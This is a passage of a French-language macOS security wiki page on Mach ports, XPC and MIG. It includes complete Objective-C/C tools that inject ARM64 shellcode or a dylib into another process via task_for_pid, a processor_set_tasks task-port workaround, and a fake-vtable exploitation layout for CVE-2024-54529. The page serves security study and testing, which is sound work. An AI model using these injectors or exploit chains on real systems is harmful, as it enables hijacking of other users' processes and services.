- et d'autres fonctions sont indiquées dans [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Notez qu'avec un droit d'envoi sur le port de tâche d'une **autre tâche**, il est possible d'effectuer ces actions sur cette autre tâche.

De plus, le port de tâche est aussi le port **`vm_map`**, qui permet à l'appelant de **lire et de manipuler la mémoire** d'une tâche à l'aide de fonctions telles que `vm_read()` et `vm_write()`. Cela signifie qu'une tâche disposant de droits d'envoi sur le port de tâche d'une autre tâche peut **injecter du code dans cette tâche**.

Rappelez-vous que, puisque **le noyau est aussi une tâche**, si quelqu'un parvient à obtenir des **droits d'envoi** sur le **`kernel_task`**, il pourra faire exécuter n'importe quoi au noyau (jailbreaks).

- Appelez `mach_task_self()` pour **obtenir le nom** de ce port pour la tâche appelante. Ce port n'est **hérité** que lors d'un **`exec()`** ; une nouvelle tâche créée avec `fork()` reçoit un nouveau port de tâche (cas particulier : une tâche reçoit aussi un nouveau port de tâche après `exec()`dans un binaire suid). La seule façon de lancer une tâche et d'obtenir son port consiste à effectuer la ["danse d'échange de ports"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) lors d'un `fork()`.
- Voici les restrictions d'accès au port (tirées de `macos_task_policy` dans le binaire `AppleMobileFileIntegrity`) :
  - Si l'application possède l'**entitlement `com.apple.security.get-task-allow`**, les processus du **même utilisateur peuvent accéder au port de tâche** (cet entitlement est couramment ajouté par Xcode pour le débogage). Le processus de **notarisation** ne l'autorisera pas dans les versions de production.
  - Les applications dotées de l'**entitlement `com.apple.system-task-ports`** peuvent obtenir le **port de tâche de n'importe quel** processus, sauf celui du noyau. Dans les anciennes versions, cet entitlement s'appelait **`task_for_pid-allow`**. Il n'est accordé qu'aux applications Apple.
  - **Root peut accéder aux ports de tâche** des applications **non** compilées avec un environnement d'exécution **renforcé** (et qui ne proviennent pas d'Apple).

**Le port de nom de tâche :** Une version non privilégiée du _port de tâche_. Il fait référence à la tâche, mais ne permet pas de la contrôler. La seule opération qui semble possible par son intermédiaire est `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Ports de thread

Les threads ont aussi des ports associés, visibles depuis la tâche qui appelle **`task_threads`** et depuis le processeur avec `processor_set_threads`. Un droit d'envoi sur le port de thread permet d'utiliser les fonctions du sous-système `thread_act`, notamment :

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

N'importe quel thread peut obtenir ce port en appelant **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Injection de shellcode dans un thread via le port de tâche

Vous pouvez récupérer un shellcode depuis :


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Compilez** le programme précédent et ajoutez les **entitlements** pour pouvoir injecter du code en tant que même utilisateur (sinon, vous devrez utiliser **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Pour que cela fonctionne sur iOS, vous devez disposer de l’entitlement `dynamic-codesigning` afin de pouvoir rendre exécutable une zone de mémoire accessible en écriture.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Injection de dylib dans un thread via le port de tâche

Sous macOS, les **threads** peuvent être manipulés via **Mach** ou à l’aide de l’**API posix `pthread`**. Le thread que nous avons généré lors de l’injection précédente a été créé à l’aide de l’API Mach ; il **n’est donc pas conforme à posix**.

Il était possible d’**injecter un simple shellcode** pour exécuter une commande, car il **n’avait pas besoin de fonctionner avec des API conformes à posix**, mais uniquement avec Mach. Des **injections plus complexes** nécessiteraient que le **thread** soit également **conforme à posix**.

Par conséquent, pour **améliorer le thread**, il doit appeler **`pthread_create_from_mach_thread`**, ce qui **créera un pthread valide**. Ce nouveau pthread pourrait ensuite **appeler dlopen** pour **charger une dylib** depuis le système. Ainsi, au lieu d’écrire un nouveau shellcode pour effectuer différentes actions, il est possible de charger des bibliothèques personnalisées.<sup>[[2]](#references)</sup>

Vous trouverez des **exemples de dylibs** dans (par exemple, celle qui génère un journal que vous pouvez ensuite consulter) :


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Détournement de thread via un port de tâche <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Dans cette technique, un thread du processus est détourné :


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="détection-de-linjection-via-task-port"></span><span class="translation-source-anchor" id="task-port-injection-detection"></span>Détection de l’injection via un port de tâche

L’appel de `task_for_pid` ou de `thread_create_*` incrémente un compteur dans la structure task du noyau, auquel on peut accéder depuis le mode utilisateur en appelant task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Ports d’exception

Lorsqu’une exception se produit dans un thread, elle est envoyée au port d’exception désigné de ce thread. Si le thread ne la traite pas, elle est envoyée aux ports d’exception de la tâche. Si la tâche ne la traite pas non plus, elle est envoyée au port de l’hôte, géré par launchd (qui en accusera réception). Ce processus s’appelle le triage des exceptions.

Notez qu’au bout du compte, si l’exception n’est pas correctement traitée, son rapport sera généralement pris en charge par le daemon ReportCrash. Il est toutefois possible qu’un autre thread de la même tâche gère l’exception ; c’est ce que font les outils de rapport de plantage comme `PLCreashReporter`.

## <span class="translation-source-anchor" id="other-objects"></span>Autres objets

### <span class="translation-source-anchor" id="clock"></span>Horloge

Tout utilisateur peut accéder aux informations sur l’horloge ; toutefois, il faut être root pour régler l’heure ou modifier d’autres paramètres.

Pour obtenir des informations, il est possible d’appeler des fonctions du sous-système `clock`, comme : `clock_get_time`, `clock_get_attributtes` ou `clock_alarm`\
Pour modifier les valeurs, on peut utiliser le sous-système `clock_priv` avec des fonctions comme `clock_set_time` et `clock_set_attributes`

### <span class="translation-source-anchor" id="processeurs-et-ensemble-de-processeurs"></span><span class="translation-source-anchor" id="processors-and-processor-set"></span>Processeurs et ensembles de processeurs

Les API de processeur permettent de contrôler un seul processeur logique au moyen de fonctions telles que `processor_start`, `processor_exit`, `processor_info` et `processor_get_assignment`.

De plus, les API d’**ensemble de processeurs** permettent de regrouper plusieurs processeurs. Il est possible de récupérer l’ensemble de processeurs par défaut en appelant **`processor_set_default`**.\
Voici quelques API intéressantes pour interagir avec l’ensemble de processeurs :

- `processor_set_statistics`
- `processor_set_tasks` : renvoie un tableau de droits d’envoi pour toutes les tâches de l’ensemble de processeurs
- `processor_set_threads` : renvoie un tableau de droits d’envoi pour tous les threads de l’ensemble de processeurs
- `processor_set_stack_usage`
- `processor_set_info`

Comme indiqué dans [**cet article**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), cela permettait autrefois de contourner la protection mentionnée précédemment pour obtenir les ports de tâche d’autres processus afin de les contrôler, en appelant **`processor_set_tasks`** et en obtenant un port d’hôte sur chaque processus.<sup>[[10]](#references)</sup>\
Aujourd’hui, il faut être root pour utiliser cette fonction, et elle est protégée : vous ne pourrez donc obtenir ces ports que sur les processus non protégés.<sup>[[10]](#references)</sup>

Vous pouvez l’essayer avec :

<details>

<summary><strong>Code de processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Informations de base

XPC, qui signifie XNU (le noyau utilisé par macOS) inter-Process Communication, est un framework de **communication entre processus** sur macOS et iOS. XPC fournit un mécanisme permettant d’effectuer des **appels de méthode sûrs et asynchrones entre différents processus** du système. Il fait partie du modèle de sécurité d’Apple et permet de **créer des applications dont les privilèges sont séparés**, dans lesquelles chaque **composant** s’exécute avec **uniquement les autorisations dont il a besoin** pour accomplir sa tâche, ce qui limite les dommages potentiels en cas de compromission d’un processus.

Pour en savoir plus sur le **fonctionnement de cette communication** et sur les raisons pour lesquelles elle **pourrait être vulnérable**, consultez :


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG - Générateur d’interfaces Mach

MIG a été créé pour **simplifier le processus de création de code pour l’IPC Mach**. En effet, la programmation d’un RPC implique de nombreuses opérations répétitives (regrouper les arguments, envoyer le message, extraire les données côté serveur...).

MIC **génère le code nécessaire** pour que le serveur et le client communiquent à partir d’une définition donnée (en IDL, langage de définition d’interface). Même si le code généré est peu élégant, un développeur n’aura qu’à l’importer, et son propre code sera bien plus simple qu’auparavant.

Pour en savoir plus, consultez :


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Confusion de types dans un gestionnaire MIG -> détournement d’une chaîne de pointeurs par une fausse vtable

Si un gestionnaire MIG **récupère un objet C++ à partir d’un identifiant fourni par un message Mach** (par exemple, depuis une Object Map interne), puis **suppose qu’il est d’un type concret précis sans vérifier son type dynamique réel**, les appels virtuels ultérieurs peuvent être dirigés par des pointeurs contrôlés par l’attaquant. Dans `coreaudiod`’s `com.apple.audio.audiohald` service (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` a utilisé l’élément recherché `HALS_Object` en tant que `ioct` et a exécuté un appel à une vtable via :<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Comme `rax` résulte de **plusieurs déréférencements**, l’exploitation nécessite une chaîne de pointeurs structurée plutôt qu’un seul écrasement. Voici une disposition qui fonctionne :

1. Dans l’**objet du tas mal interprété** (traité comme `ioct`), placer un **pointeur à +0x68** vers une zone de mémoire contrôlée par l’attaquant.
2. Dans cette zone de mémoire contrôlée, placer un **pointeur à +0x0** vers une **fausse vtable**.
3. Dans la fausse vtable, écrire la **cible de l’appel à +0x168**, afin que le gestionnaire saute vers du code choisi par l’attaquant lorsqu’il déréférence `[rax+0x168]`.

Schématiquement :

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Triage avec LLDB pour localiser le gadget

1. **Placer un point d’arrêt sur le gestionnaire à l’origine de la défaillance** (ou `mach_msg`/`dispatch_mig_server`) et déclencher le crash pour confirmer la chaîne de dispatch (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Dans la frame du crash, désassembler le code pour relever le **décalage de l’emplacement de l’appel indirect** (`call qword ptr [rax + 0x168]`).
3. Examiner les registres et la mémoire pour vérifier la provenance de `rdi` (objet de base) et de `rax` (pointeur de vtable), et déterminer si les décalages ci-dessus sont accessibles avec des données contrôlées.
4. Utiliser la carte des décalages pour façonner le tas selon la chaîne **0x68 -> 0x0 -> 0x168** et transformer la confusion de types en un détournement fiable du flux d’exécution au sein du service Mach.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Ports Mach – documentation Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Injection de code sur macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – injection d’une dylib par dlopen dans une tâche Mach distante (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Ne parlez pas tous en même temps : élévation des privilèges sur macOS par usurpation de jeton d’audit – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
